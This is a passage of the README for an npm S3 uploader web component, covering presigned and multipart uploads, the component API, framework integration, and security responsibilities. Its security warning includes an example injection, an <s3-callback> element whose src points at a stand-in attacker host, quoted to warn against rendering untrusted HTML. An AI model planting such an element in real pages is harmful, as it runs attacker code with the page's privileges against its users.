# @csbc-dev/s3-uploader

`@csbc-dev/s3-uploader` is a headless **S3 (and S3-compatible) blob store** component built on wc-bindable-protocol.

It is not a visual UI widget.
It is an **I/O node** that connects an upload pipeline to reactive state — with first-class progress, multipart, retry, and post-process hooks.

- **input / command surface**: `file`, `trigger`, `bucket`, `prefix`, `key`, `content-type`
- **output state surface**: `url`, `key`, `objectKey`, `etag`, `progress`, `loading`, `uploading`, `completed`, `metadata`, `error`

`@csbc-dev/s3-uploader` follows the CSBC (Core/Shell Bindable Component) architecture:

- **Core** (`S3Core`) lives server-side. Owns AWS credentials, signs URLs, runs post-process hooks.
- **Shell** (`<s3-uploader>`) lives in the browser. Picks the file, PUTs **directly to S3**, reports progress.
- **Bytes never traverse the WebSocket** — only signing requests, progress, and completion notifications do.
- frameworks and binding systems consume it through [wc-bindable-protocol](https://github.com/wc-bindable-protocol/wc-bindable-protocol)

In the CSBC taxonomy this is the **Case C** shape: the Core owns decisions and policy on the server, while the Shell is a browser-anchored execution engine for a data plane the server cannot perform on the browser's behalf.

**No AWS SDK required.** SigV4 presigning is implemented with the Web Crypto API. The only runtime dependencies are `@wc-bindable/core` and `@wc-bindable/remote`.

## Why this exists

Building a "user uploads a file to S3" feature normally requires:
a server endpoint that mints presigned URLs, browser-side `XMLHttpRequest` with progress events,
multipart orchestration for large files, retry logic, abort handling, and a callback path
back to the server when the upload finishes (DB insert, virus scan, thumbnailer, ...).

`@csbc-dev/s3-uploader` moves all of that behind two custom elements and a server-side `S3Core`,
exposing the result as bindable state.

## Architecture

```
[Browser]  <s3-uploader>  ─WS─►  S3Core  ──presigned PUT──►  AWS S3
                              │
                              └─►  registerPostProcess hook  (DB / scan / thumbnail)
```

| Operation | Where it runs |
|---|---|
| Single PUT | Browser — direct to S3 |
| Multipart Initiate (`POST /<key>?uploads`) / Complete (`POST /<key>?uploadId=…`) / Abort (`DELETE /<key>?uploadId=…`) | Server (Provider presigns the control-plane URL and `fetch()`es it itself — this is **not** the "presigned POST" browser-upload form) |
| Per-part PUT | Browser — direct to S3, parallel up to `multipart-concurrency` |
| Post-process (DB / scan / thumbnail) | Server (`core.registerPostProcess(fn)`) |
| Browser-side callbacks (UI updates) | Browser (`<s3-callback>`) |

## Install

```bash
npm install @csbc-dev/s3-uploader
```

No peer dependencies required.

## Quick Start

### 1. Server (Node)

Use the `/server` subpath — the default barrel pulls in the browser custom
elements (`HTMLElement`-based) and is not safe to load from Node.

```ts
import { WebSocketServer } from "ws";
import { RemoteShellProxy, WebSocketServerTransport } from "@wc-bindable/remote";
import { S3Core, AwsS3Provider } from "@csbc-dev/s3-uploader/server";

const provider = new AwsS3Provider(); // reads AWS_* env vars

const wss = new WebSocketServer({ port: 8080 });
wss.on("connection", (ws) => {
  const core = new S3Core(provider);
  // Set here, out of the browser's reach: the client can neither read another
  // prefix nor write to it. See "Security" for who user 123 should be.
  core.bucket = "my-uploads";
  core.prefix = "user/123/";

  // Server-side post-process hook (DB / scan / thumbnail / ...).
  // `objectKey` is where the object is stored, prefix included; `key` alone
  // ("photo.jpg") is the same for every user.
  core.registerPostProcess(async ({ objectKey, etag, size }) => {
    await db.upsertAsset({ objectKey, etag, size });
  });

  // Log failures with the original exception (class, stack, cause, extra
  // fields). The browser only gets `core.error`'s plain { name, message };
  // `core.originalError` is not part of the wire contract and stays here.
  core.addEventListener("s3-uploader:error", () => {
    if (core.originalError) logger.error(core.originalError);
  });

  new RemoteShellProxy(core, new WebSocketServerTransport(ws));

  // REQUIRED: clean up when the WS drops mid-upload. Without this, an
  // interrupted multipart leaves orphan parts in S3 (and you keep paying
  // for them) — the client cannot signal abortMultipart through a dead
  // control channel, so this server-side hook is the only path that
  // actually cancels. Cheap no-op when no upload is in flight.
  ws.on("close", () => core.abort());
});
```

Required environment: `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY`, `AWS_REGION`
— the constructor throws when one is missing. `AWS_SESSION_TOKEN` is read too.
Credentials are read **once**, when the provider is created: if yours expire,
create a new `AwsS3Provider` when they rotate.

> **Always wire `ws.on("close", () => core.abort())`.** It is the load-bearing
> piece that keeps S3 from accumulating orphan multipart uploads when a
> connection drops. The browser-side Shell will mark itself aborted and
> stop spending bandwidth, but it cannot reach S3's abortMultipart endpoint
> without going through the Core.

### 2. Browser

```html
<!-- Only for pages served as plain files. A bundler or a dev server such as
     Vite resolves these names itself: leave the map out there. -->
<script type="importmap">
{ "imports": {
  "@wc-bindable/core": "/node_modules/@wc-bindable/core/dist/index.js",
  "@wc-bindable/remote": "/node_modules/@wc-bindable/remote/dist/index.js"
} }
</script>

<script>globalThis.S3_REMOTE_CORE_URL = "ws://localhost:8080";</script>
<script type="module" src="/node_modules/@csbc-dev/s3-uploader/src/auto/remoteEnv.min.js"></script>

<input type="file" id="picker" />
<button id="go">Upload</button>
<progress id="bar" max="1"></progress>
<a id="dl" hidden></a>

<s3-uploader id="s3" multipart-threshold="8388608"></s3-uploader>

<s3-callback for="#s3" on="progress">
  <script type="module">
    export default ({ loaded, total }) => {
      document.getElementById("bar").value = total ? loaded / total : 0;
    };
  </script>
</s3-callback>

<s3-callback for="#s3" on="completed">
  <script type="module">
    export default (done, { host }) => {
      if (!done) return;
      const dl = document.getElementById("dl");
      dl.href = host.url; dl.textContent = "open"; dl.hidden = false;
    };
  </script>
</s3-callback>

<script type="module">
  document.getElementById("go").onclick = () => {
    const s3 = document.getElementById("s3");
    s3.file = document.getElementById("picker").files[0];
    s3.trigger = true; // single PUT or multipart, chosen by file size
  };
</script>
```

## Security — your responsibilities

The Quick Start example above is **deliberately minimal** and is **not production-ready**.
The Core runs in your server process and trusts whatever you hand it — that means
authentication, per-user scoping, and input validation are your job, not the
library's. At minimum wire the following before exposing this to real users:

- **Authenticate the WebSocket.** `new WebSocketServer({ port: 8080 })` accepts
  anyone who can reach the port. Verify a session cookie / bearer token during
  the HTTP upgrade, on the HTTP **server** — a `WebSocketServer` has no
  `"upgrade"` event, so a handler registered on it never runs and every
  connection is let in:

  ```ts
  const wss = new WebSocketServer({ noServer: true });
  httpServer.on("upgrade", async (req, socket, head) => {
    const user = await authenticate(req).catch(() => null); // yours
    if (!user) {
      socket.write("HTTP/1.1 401 Unauthorized\r\n\r\n");
      socket.destroy();
      return;
    }
    wss.handleUpgrade(req, socket, head, (ws) => wss.emit("connection", ws, req, user));
  });
  ```

- **Bind `core.prefix` to the authenticated user.** `core.prefix = "user/123/"`
  in the example is hard-coded for brevity. In production resolve the user id
  from the authenticated session and set the prefix per-connection. The browser
  cannot change it: `bucket` and `prefix` are refused when they come over the
  connection, and so are `requestDownload` and `deleteObject`, which act on any
  key the caller names. [Opening them](#what-the-browser-may-reach) gives that
  control to whoever holds the connection.
- **Decide what happens when the key is taken.** The key defaults to the file
  name, and S3 replaces an existing object without asking: two uploads of
  `image.jpg` under one prefix leave one object. Give each upload a key of its
  own (``el.key = `${crypto.randomUUID()}/${file.name}` ``), or create the
  provider with `preventOverwrite: true` so the second one fails with 412.
- **Validate `key` before signing.** The signer refuses keys with a `.` or `..`
  path segment (no URL can carry them) and strips leading slashes. Control
  characters and overlong keys (S3 allows 1 024 bytes, prefix included) are up
  to you: wrap `IS3Provider` (see "Extension points" below). A
  `registerPostProcess` hook is too late, the object is stored by then.
- **Constrain `content-type`.** If you serve the presigned GET URL into a
  `<a>` / `<iframe>`, a user-supplied `text/html` upload becomes stored XSS.
  (1) Allowlist the type in a provider wrapper, as in the recipe below. The
  declared type is part of the signature, so the browser cannot store another
  one — but it is still only a label; nothing looks at the bytes. A type-less
  upload has nothing to sign: reject it if you rely on the allowlist.
  (2) Create the provider with `downloadContentDisposition: "attachment"`, so
  the file is downloaded instead of rendered whatever its type.
  (3) Serve uploads from a separate, cookie-less origin.
- **Enforce a max file size.** This component has no built-in cap. The size the
  browser declared reaches `presignUpload` / `initiateMultipart` as `opts.size`:
  throw there when it is too large. A presigned URL does not limit how much is
  sent, so a client can still declare 1 byte and PUT 5 GB;
  [`verifyObject`](#what-hooks-are-told) rejects that upload afterwards.
- **Do not trust a scan of an object that can still change.** A presigned PUT
  URL works until it expires (15 minutes by default), also after the upload has
  completed and passed your virus scan. Either create the provider with
  `preventOverwrite: true`, which makes the URL useless once the object exists,
  or scan under a staging prefix and copy what passed to its final key — the
  browser never gets a URL for that one.

### What the browser may reach

A Core opens to its connection what `<s3-uploader>` needs to run an upload, and
the `contentType` input. The rest is for server code only, unless you open it by
name:

```ts
const AlbumCore = S3Core.withClientAccess({
  inputs: ["prefix"],             // "bucket" | "prefix"
  commands: ["requestDownload"],  // "requestDownload" | "deleteObject"
});
const core = new AlbumCore(provider);
```

With `prefix` open, the value the server set is only a default: the client can
replace it with any other, and a removed attribute replaces it with none. An
element with a `bucket` / `prefix` attribute whose server does not open it
dispatches one `s3-uploader:error` (`code`
`WC_BINDABLE_UNDECLARED_INPUT`), and uploads go where the server says.

### Extension points

The Core's "accept input → sign → run hook" pipeline has two seams you can hook
today without forking:

| What you want to reject / enforce | Where to hook |
|---|---|
| Key / declared size / content-type before any URL is minted | Wrap `IS3Provider` and throw from `presignUpload` / `initiateMultipart` (`opts.size`, `opts.contentType`). The Core publishes the throw on its `error` property (the browser receives one `s3-uploader:error` with `{ name, message }` — see [Error types](#error-types)) and leaves no S3 state behind. |
| Post-upload checks (virus scan, DB insert, allowlist) | `core.registerPostProcess(ctx => …)`. Throwing here rejects the upload — see "Post-process failure semantics" below. |

A dedicated `registerValidate` hook running **before** presign (so it can reject
without minting a URL) is on the roadmap; until it lands, the provider wrapper
is the supported equivalent.

#### Provider wrapper recipe — Content-Type allowlist

Pre-presign rejection avoids the post-process hook's "bytes are already in S3"
window (extra cost, brief visibility, audit trail noise). Wrap your real
provider, gate `presignUpload` / `initiateMultipart`, and pass the wrapper to
`new S3Core(wrapper)`:

```ts
import {
  AwsS3Provider, S3Core,
  type IS3Provider, type S3RequestOptions,
} from "@csbc-dev/s3-uploader/server";

const ALLOWED = new Set([
  "image/png", "image/jpeg", "image/webp", "application/pdf",
]);

class ContentTypeAllowlist implements IS3Provider {
  constructor(private inner: IS3Provider) {}
  private _check(opts: S3RequestOptions): void {
    if (!opts.contentType || !ALLOWED.has(opts.contentType)) {
      throw new Error(`[upload] content-type not allowed: ${opts.contentType ?? "<none>"}`);
    }
  }
  presignUpload(key: string, opts: S3RequestOptions) {
    this._check(opts);
    return this.inner.presignUpload(key, opts);
  }
  initiateMultipart(key: string, opts: S3RequestOptions) {
    this._check(opts);
    return this.inner.initiateMultipart(key, opts);
  }
  // Pass-through for the rest. They act on an upload that got past _check, or
  // are called by your own server code.
  presignDownload(k: string, o: S3RequestOptions) { return this.inner.presignDownload(k, o); }
  presignPart(k: string, u: string, n: number, o: S3RequestOptions) { return this.inner.presignPart(k, u, n, o); }
  completeMultipart(k: string, u: string, p: any, o: S3RequestOptions) { return this.inner.completeMultipart(k, u, p, o); }
  abortMultipart(k: string, u: string, o: S3RequestOptions) { return this.inner.abortMultipart(k, u, o); }
  deleteObject(k: string, o: S3RequestOptions) { return this.inner.deleteObject(k, o); }
  // Only needed with `verifyObject`.
  headObject(k: string, o: S3RequestOptions) { return this.inner.headObject!(k, o); }
}

const core = new S3Core(new ContentTypeAllowlist(new AwsS3Provider()));
```

The throw surfaces as one `s3-uploader:error` on the Shell — detail
`{ name: "Error", message: "[upload] content-type not allowed: …" }`, a plain
object rather than the `Error` you threw (see
[how errors cross the wire](#how-errors-cross-the-remote-boundary)) — no
presigned URL is minted, and S3 sees nothing. A client that declares an allowed
type and sends another is stopped by S3: the type is signed. Use the same shape
for max-size (`opts.size`) / key-shape / per-tenant checks.

> Note that `opts.contentType` is `undefined` whenever the element has no
> `content-type` attribute and the picked `File` has an empty `type` (the
> browser leaves it empty for unrecognised extensions), so an allowlist like
> the one above rejects such files — decide explicitly whether that is what
> you want.

## Remote wire values (`@wc-bindable/remote` ≥ 0.10)

Since 0.10, `@wc-bindable/remote` transmits only strict JSON values
(`JsonValue`) in both directions and rejects everything else instead of
coercing it the way `JSON.stringify` used to:

- **An object member whose value is `undefined` rejects the whole value** —
  it is not dropped. So do `NaN` / `Infinity`, `Date`, `Map` / `Set`, and any
  class instance including `Error` (a `toJSON` method does not help).
- Since 0.13, a string — or an object key — that contains an unpaired
  UTF-16 surrogate (`"\uD800"`) is not a `JsonValue` either. An object key
  (the `key` attribute / property, or the file name it defaults to) or a
  `bucket` / `prefix` / `content-type` value with one is refused by the
  browser-side proxy (`WC_BINDABLE_INVALID_JSON_VALUE`) before anything is
  sent, and the Shell dispatches the rejection. (Up to 0.12 it was sent,
  and the bundled SigV4 signer encodes the surrogate as U+FFFD, so the
  object was stored under a key other than the one requested.)
- A rejected **property value** is dropped by `RemoteShellProxy` with a
  server-side warning (`dropped update for "…"`); the browser keeps its last
  value. A rejected **command result** rejects the RPC with
  `WC_BINDABLE_INVALID_RETURN_VALUE`. A rejected **argument** is refused by
  the browser-side proxy before sending (`WC_BINDABLE_INVALID_JSON_VALUE`).

`S3Core` and `<s3-uploader>` keep their own traffic inside that contract:
`error` is published as a plain `{ name, message }` (the exception itself
stays on the server as `core.originalError`), `metadata` omits a
missing `size` / `contentType` instead of carrying `undefined`, the Shell
omits an unset trailing argument (e.g. the content type of a type-less
`File`), and the Core drops `undefined` members (including `undefined`
header values) from the `PresignedUpload` / `PresignedDownload` your
provider returns. What the Core cannot fix is a provider or wrapper that
returns other non-JSON values — e.g. a `Date` as `expiresAt` (it must be a
number, epoch ms) — or a `registerPostProcess` / provider code path that
relies on a class-instance error reaching the browser. Those now fail
loudly: the RPC rejects with the code above and the Shell dispatches it as
`s3-uploader:error`.

Keep `@wc-bindable/remote` on the same range as this package on both ends
(`^0.14` for this release), and this package on the same version on both ends.
Your server constructs `RemoteShellProxy` from
**its own** dependency, so a server on 0.10 or later applies these rules
even to an `@csbc-dev/s3-uploader` that predates them (0.1.x) — the
combination that silently loses Core-side errors and `metadata`.

## Component API

### `<s3-uploader>` attributes

| attribute | type | default | meaning |
|---|---|---|---|
| `bucket` | string | (server) | S3 bucket name. Refused unless the server [opens it](#what-the-browser-may-reach) |
| `prefix` | string | (server) | joined in front of the key with one `/`. Refused unless the server [opens it](#what-the-browser-may-reach) |
| `key` | string | filename | explicit object key (else derived from `file.name`, or `upload-<timestamp>` for a nameless `Blob`). An existing object under the same key is replaced |
| `content-type` | string | `file.type` | MIME override |
| `multipart-threshold` | bytes | `8388608` (8 MiB) | files larger than this go through multipart |
| `multipart-concurrency` | int | `4` | parallel part PUTs |
| `put-retries` | int | `3` | per-PUT retries on top of the initial attempt (0 disables) |
| `put-stall-timeout` | ms | `0` (off) | give up a PUT that shows no progress for this long, and retry it. Without it an upload whose connection goes silent waits until `abort()` |

A value that is not a number in range — `multipart-threshold="8MB"`, say — is
ignored in favour of the default.

### `<s3-uploader>` JS-only properties and methods

| property / method | meaning |
|---|---|
| `file` | the `Blob`/`File` to upload. Setting `file` is **passive** — it stores the value and does nothing else. The pending upload is not aborted, restarted, or re-keyed. The new value is consumed by the next `upload()` call (or `trigger=true`). To replace an in-flight upload's payload, follow the full await-then-restart pattern documented on `upload()` below (call `abort()`, await the prior promise's settlement, then set `file` and re-trigger). |
| `upload()` | explicit start. Returns the final download URL. Re-entry is a no-op: a call while another upload is in flight returns the existing in-flight promise (same outcome, no second run). A call from a `completed` or `error` listener is not re-entry: that upload is over, and the call starts the next one with a promise of its own. If the connection was lost since the last upload, a new one is opened. To cancel and restart with new inputs, call `abort()`, await the prior promise's settlement, then call `upload()` again. Example:<br/>`const p = el.upload(); el.abort(); await p.catch(() => {}); await el.upload();` |
| `trigger` | attribute-/binding-driven convenience: setting it to `true` calls `upload()` and resets to `false` on completion. Prefer `upload()` from imperative code — `trigger` exists so reactive frameworks can drive the component as a property. **Edge-driven command semantics:** setting `trigger=true` while an upload is already in flight is silently ignored — no state change, no `s3-uploader:trigger-changed` event, no second upload. Only the rising edge from `false` to `true` (when no upload is in flight) starts a run. Setting it in a `completed` or `error` listener starts the next upload, so a queue can be written as "on `completed`, take the next file"; `trigger-changed` reports `false` and then `true` again. (An `error` listener that always retries never stops — count.) To cancel and re-run, see `upload()` above for the full await-then-restart pattern — `abort(); trigger = true` without awaiting the prior promise's settlement is a silent no-op. |
| `abort()` | cancel the current upload. Its promise rejects at once with `upload aborted.`, and one `s3-uploader:error` is dispatched. Also triggers server-side multipart cleanup when applicable. What the server has already begun is not undone: a file S3 has received in full stays there, and [post-process hooks run to the end](#when-the-upload-is-cancelled-while-hooks-run). Called after an upload completed, it clears the results (`url`, `etag`, `completed`, …). Removing or moving the element does the same as `abort()`. Note: the `_currentUpload` slot clears only once the aborted promise settles — see `upload()` above for the cancel-and-restart pattern. Calling `upload()` or setting `trigger=true` immediately after `abort()` (without awaiting the prior promise) will observe the still-settling aborted run and be treated as re-entry (returning that promise / silent no-op). |

`key` is a dual-role property: set/attribute it before upload to force the object key,
then read it as state to get the resolved key emitted by the Core (`s3-uploader:key-changed`).

> **Class name vs. tag name.** The default element name is `<s3-uploader>`
> (configurable via `bootstrapS3({ tagNames: …})`), but the exported class is
> `WcsS3` (and `WcsS3Callback`) — the `Wcs` prefix is the package-wide class
> namespace across `@wc-bindable/*`. Tag names are domain-specific per package
> (`<ai-agent>`, `<s3-uploader>`, `<auth0-gate>`, ...) — when grepping, look
> for the tag string in templates and the class symbol in JS.

### `<s3-uploader>` state (read-only, dispatched as events)

| property | event | description |
|---|---|---|
| `url` | `s3-uploader:url-changed` | presigned GET URL after completion |
| `key` | `s3-uploader:key-changed` | the key of the current upload, **without** the prefix — the form Core commands take |
| `objectKey` | `s3-uploader:objectKey-changed` | where the object is stored: prefix and key |
| `etag` | `s3-uploader:etag-changed` | server-issued ETag (quotes stripped) |
| `progress` | `s3-uploader:progress-changed` | `{ loaded, total, phase }` (coalesced on the server). `phase`: `idle` → `signing` → `uploading` → `completing` (S3 merges the parts, hooks run) → `done`. `loaded` goes back when a PUT is retried |
| `loading` | `s3-uploader:loading-changed` | true from the start of an upload until it is settled, post-process hooks included |
| `uploading` | `s3-uploader:uploading-changed` | the same without the signing at the start |
| `completed` | `s3-uploader:completed-changed` | true after post-process succeeds |
| `metadata` | `s3-uploader:metadata-changed` | `{ size?, contentType? }` — a member is omitted (not `undefined`) when unknown, e.g. `contentType` for a `File` with no `type` and no `content-type` attribute |
| `error` | `s3-uploader:error` | error object on failure, until the next upload starts |

`url`, `etag` and `completed` of the previous upload are cleared when the next
one starts.

### `<s3-callback>`

```html
<s3-callback for="#s3" on="completed">
  <script type="module">
    export default (detail, { event, host }) => { /* ... */ };
  </script>
</s3-callback>
```

| attribute | meaning |
|---|---|
| `on` | event short name (`completed`, `progress`, `error`, `url`, `key`, `etag`, `loading`, `uploading`, `metadata`) or full event name with `:` |
| `for` | optional CSS selector for the host. Defaults to the nearest `<s3-uploader>` ancestor |
| `src` | optional external module URL instead of inline `<script>` |

The host is looked up once, when the callback is connected or `for` changes: it
has to be in the document by then. Events that arrive before the module has
loaded are not replayed. When the module does not load, has no default function,
or the function throws, the element dispatches `s3-callback:error` (bubbling,
`detail` is the error) and logs it to the console; `preventDefault()` keeps it
out of the console. The upload goes on either way.

> **CSP note.** The inline `<script type="module">` body is not evaluated by
> the page's normal module loader — `<s3-callback>` wraps it in a Blob
> and dynamic-`import()`s the resulting `blob:` URL. That means a strict CSP
> needs `script-src 'self' blob:` (and `worker-src` is irrelevant here).
> If `blob:` is not allowed, use the `src` attribute to point at a real
> module URL instead — or skip `<s3-callback>` entirely and subscribe
> through the wc-bindable adapter your framework already uses (see below).

> **Security warning — XSS-equivalent vector.** `<s3-callback>`
> dynamic-imports arbitrary ES modules from either its inline
> `<script type="module">` child or its `src` attribute. Both are an
> XSS-equivalent escalation when the surrounding HTML comes from an
> untrusted source: an attacker who can inject
> `<s3-callback src="https://attacker.example/evil.js">` will have
> their module executed with the same privileges as the page.
>
> Do **NOT** mount this element in any context that renders untrusted HTML
> (comments, user-authored content, server-rendered tenant pages without
> sanitisation, etc.). For trusted contexts, pair it with a strict CSP
> (`script-src` / `trusted-types`) that restricts which module URLs are
> loadable. See the `S3Callback` class JSDoc for the full contract.

#### When NOT to use `<s3-callback>`

`<s3-callback>` is the recommended path for **vanilla / no-framework**
pages, because the inline script keeps callback logic colocated with the
markup. For framework-driven apps, prefer the wc-bindable subscription that
your framework already speaks (`useWcBindable` in React/Vue, Svelte's
`use:wcBindable`, etc.) — bind to `<s3-uploader>` directly and read `progress`,
`completed`, `error` as reactive values. The callback element duplicates
that capability with extra DOM and a `blob:` requirement.

Strict-CSP environments (no `blob:` in `script-src`) should also drop the
callback element and bind through the framework adapter. The data plane is
the same — only the surface changes.

### Event naming

Every observable property emits `s3-uploader:<name>-changed` — including boolean
state like `completed-changed`. The `-changed` suffix is applied uniformly
because framework bindings and the Remote proxy derive event names from
`wcBindable.properties` declaratively (`name → ${name}-changed`). Renaming
`completed-changed` to `completed` for readability would require every binder
to carry a per-property exception table, so the cost to the ecosystem
outweighs the local readability win.

The one exception is `error`, which dispatches as `s3-uploader:error` (no suffix)
because it is a signal, not a state transition.

## Framework Integration

`<s3-uploader>` is CSBC + `wc-bindable-protocol`, so it works with any framework
through the thin adapters in `@wc-bindable/*`. The progress bar, completion
banner, and error surface in every example below are reactive views of the
**same** Shell state — no framework-specific upload code, no `useEffect` /
`onMounted` orchestration of XHRs.

For strict-CSP environments where `<s3-callback>` is not viable
(see [the CSP note](#s3-callback)), the framework adapters are also
the recommended substitute.

### React

`useWcBindable` returns a **callback ref**, not a `RefObject` — there is no
`.current`. Capture the element with a small fan-out callback ref so the
imperative `file=` / `trigger=true` assignments still have something to
target:

```tsx
import { useWcBindable } from "@wc-bindable/react";
import { useCallback, useRef, useState } from "react";
import type { WcsS3Values } from "@csbc-dev/s3-uploader";

type S3Element = HTMLElement & { file: Blob | null; trigger: boolean };

function Uploader() {
  const [bindRef, { progress, completed, url, error }] =
    useWcBindable<HTMLElement, WcsS3Values>();
  const [s3, setS3] = useState<S3Element | null>(null);
  const fileInput = useRef<HTMLInputElement>(null);

  // Fan out one ref slot to (a) the wcBindable subscriber and (b) our
  // imperative handle. React calls callback refs on mount with the node
  // and on unmount with null.
  const setS3Ref = useCallback((node: HTMLElement | null) => {
    bindRef(node);
    setS3(node as S3Element | null);
  }, [bindRef]);

  const onUpload = () => {
    const file = fileInput.current?.files?.[0];
    if (!file || !s3) return;
    s3.file = file;
    s3.trigger = true;
  };

  return (
    <>
      <s3-uploader ref={setS3Ref} multipart-threshold="8388608" />
      <input type="file" ref={fileInput} />
      <button onClick={onUpload}>Upload</button>
      <progress value={progress?.total ? progress.loaded / progress.total : 0} />
      {completed && url && <a href={url}>Download</a>}
      {error && <p className="error">{(error as Error).message}</p>}
    </>
  );
}
```

### Vue

```vue
<script setup lang="ts">
import { useWcBindable } from "@wc-bindable/vue";
import type { WcsS3Values } from "@csbc-dev/s3-uploader";

const { ref: s3Ref, values } = useWcBindable<HTMLElement, WcsS3Values>();

function onUpload(e: Event) {
  const file = (e.target as HTMLInputElement).files?.[0];
  const s3 = s3Ref.value as any;
  if (!file || !s3) return;
  s3.file = file;
  s3.trigger = true;
}
</script>

<template>
  <s3-uploader :ref="s3Ref" multipart-threshold="8388608" />
  <input type="file" @change="onUpload" />
  <progress :value="values.progress?.total ? values.progress.loaded / values.progress.total : 0" />
  <a v-if="values.completed && values.url" :href="values.url">Download</a>
  <p v-if="values.error" class="error">{{ values.error.message }}</p>
</template>
```

### Svelte

```svelte
<script>
import { wcBindable } from "@wc-bindable/svelte";

let s3El;
let progress = $state({ loaded: 0, total: 0 });
let completed = $state(false);
let url = $state("");
let error = $state(null);

function onUpload(e) {
  const file = e.target.files?.[0];
  if (!file || !s3El) return;
  s3El.file = file;
  s3El.trigger = true;
}
</script>

<s3-uploader bind:this={s3El} multipart-threshold="8388608"
  use:wcBindable={{ onUpdate: (name, v) => {
    if (name === "progress") progress = v;
    if (name === "completed") completed = v;
    if (name === "url") url = v;
    if (name === "error") error = v;
  }}} />

<input type="file" on:change={onUpload} />
<progress value={progress.total ? progress.loaded / progress.total : 0} />
{#if completed && url}<a href={url}>Download</a>{/if}
{#if error}<p class="error">{error.message}</p>{/if}
```

### Vanilla — `bind()` directly

When you do not want to take the callback element's `blob:` CSP cost (or
just prefer imperative wiring), subscribe with `bind()`:

```javascript
import { bind } from "@wc-bindable/core";

const s3 = document.querySelector("s3-uploader");
const bar = document.getElementById("bar");

bind(s3, (name, value) => {
  if (name === "progress") {
    bar.value = value.total ? value.loaded / value.total : 0;
  } else if (name === "completed" && value === true) {
    bar.value = 1;
  }
});

document.getElementById("go").onclick = () => {
  s3.file = document.getElementById("picker").files[0];
  s3.trigger = true;
};
```

### What the adapters do *not* cover

The adapters subscribe to **state**. The two browser-side actions —
choosing a `File` and starting the upload — stay imperative because both
are gestures the framework's reactive layer should not own:

- `s3.file = file` runs on a user-driven `<input type="file">` change. Most
  frameworks treat the `FileList` as escape-hatch territory and do not
  reactively bind it.
- `s3.trigger = true` (or `s3.upload()`) is a command, not state. Like
  `fetch()` itself, it should fire from an event handler, not from a render
  cycle.

Everything downstream of those two lines — progress, completion, errors —
is fully reactive through the adapter.

## Multipart sizing

- Default part size: 8 MiB.
- Auto-scaled upward to fit S3's 10 000-part hard cap: `partSize = max(5 MiB, requested, ceil(size / 9999))`.
- The server signs the first 100 parts when the upload starts and the others one
  by one as their turn comes, so the size of the opening message does not depend
  on the size of the file.
- The Core merges only a complete set: `completeMultipart` with a part missing
  is rejected instead of producing a shorter object.
- Files ≤ `multipart-threshold` use a single PUT and skip the multipart machinery entirely.

## Multipart URL lifetime

Each part URL is individually signed with the provider's `defaultExpiresInSeconds`
(default **15 minutes**), carried through to the browser as `part.expiresAt`.

For a large file on a slow link, the tail parts can reach their turn well
after the initial window — so the Shell **re-signs on demand** rather than
letting them 403:

- **Eager refresh.** Before each PUT, if the part URL has less than 60 s of
  TTL remaining, the Shell calls `signMultipartPart(key, uploadId, partNumber)`
  on the Core to mint a fresh URL. No exponential-backoff cost, no failed PUT.
- **403 fallback.** If the URL still 403s mid-upload (e.g. clock skew, the
  eager check was off), the Shell re-signs once and retries immediately. A
  second 403 is treated as a genuine deny and surfaced to `error`.

You do not need to configure anything — the behavior is automatic. If you
front the Core with your own `IS3Provider`, implement `presignPart` to return
a fresh URL each call; the Core treats it as side-effect-free.

Any `headers` your `presignPart` returns (SSE-C, custom auth, etc.) are
forwarded to the Shell on both the initial signing and every re-sign and
echoed on the part PUT — the multipart path is symmetrical with the single
PUT path.

### Server-side requests to S3

Starting, completing and aborting a multipart upload are requests your server
makes. `AwsS3Provider` gives up on them after `controlPlaneTimeoutMs` (default
30 s) — except the completion, which has `completeMultipartTimeoutMs` (default
10 min), because S3 assembles the object while the request is open and that
[can take minutes](https://docs.aws.amazon.com/AmazonS3/latest/API/API_CompleteMultipartUpload.html).
A completion S3 answers with a 5xx, 429 or `SlowDown` / `InternalError` is
retried three times. When it fails for good the parts are discarded, and the
file has to be uploaded again; after a timeout the object may exist even so.

### Single-PUT URL lifetime

The single-PUT path does **not** re-sign on demand. The presigned PUT URL is
issued once at `requestUpload()` time and used as-is for the whole upload —
including any retry. A PUT that 403s mid-flight (signature expired) is
classified as a non-retriable 4xx by the default policy and surfaces to
`error` immediately; `put-retries` is not consumed because retrying with the
same expired URL would 403 again.

In practice this only matters for the long-tail combination of (a) a small
file under `multipart-threshold` and (b) a link slow enough to take longer
than the presign TTL (default **15 minutes**). At that size a typical link
finishes in seconds, so the window is narrow. If you support genuinely slow
clients (satellite, weak mobile) where a single ≤ 8 MiB PUT can run past
15 minutes:

- **Lower the threshold** so those uploads route through multipart, which
  has the lazy-refresh + 403-retry behavior described above.
  `<s3-uploader multipart-threshold="1048576">` (1 MiB) is a reasonable floor.
- **Or widen the TTL** for that workload via
  `new AwsS3Provider({ defaultExpiresInSeconds: 3600 })` — capped at SigV4's
  hard maximum of 7 days.

First-class single-PUT re-sign (eager refresh + 403-retry on the single path,
mirroring multipart) is on the same roadmap as `registerValidate`; PRs
welcome.

## Retry policy

`put-retries` (default 3) applies to **every browser-originated PUT** — single uploads and per-part PUTs alike.

| condition | retried? |
|---|---|
| network error (XHR `error`) | yes |
| HTTP 5xx | yes |
| HTTP 408 / 429 | yes |
| other 4xx | no (won't fix itself) |
| no progress for `put-stall-timeout` | yes |
| user `abort()` | no (loop bails immediately) |

Once one part of a multipart upload has failed for good, the others are
cancelled and the failure is reported. `Retry-After` is not read.

Backoff: 250 ms → 500 ms → 1000 ms → 2000 ms (capped at 4000 ms).

## Presigned URL TTL

The `url` property holds a **presigned GET URL** that AWS will honor for a
bounded time — after expiry it returns `AccessDenied` and cannot be renewed.
Treat it as a one-shot link, not a durable identifier.

- Default lifetime: **15 minutes** (`defaultExpiresInSeconds: 900` on
  `AwsS3Provider`).
- Overridable globally: `new AwsS3Provider({ defaultExpiresInSeconds: 3600 })`.
- Overridable per-request: pass `expiresInSeconds` in `S3RequestOptions`.
- Hard cap: SigV4 allows at most **7 days** — the provider does not currently
  widen beyond that.

**Do not persist `url` to a database or let users bookmark it.** Store the
stable `objectKey` instead and mint a fresh presigned URL on demand from an
endpoint of yours: `provider.presignDownload(objectKey, { bucket })`. (`key` is
relative to the prefix: `core.requestDownload(key)` finds the object only on a
Core with the same `bucket` and `prefix`.)

## Post-process failure semantics

When a `registerPostProcess` hook throws, the contract is:

| state | value |
|---|---|
| S3 object | **retained** (the bytes are already in the bucket at that point) |
| `completed` | stays `false` |
| `uploading`, `loading` | set to `false` |
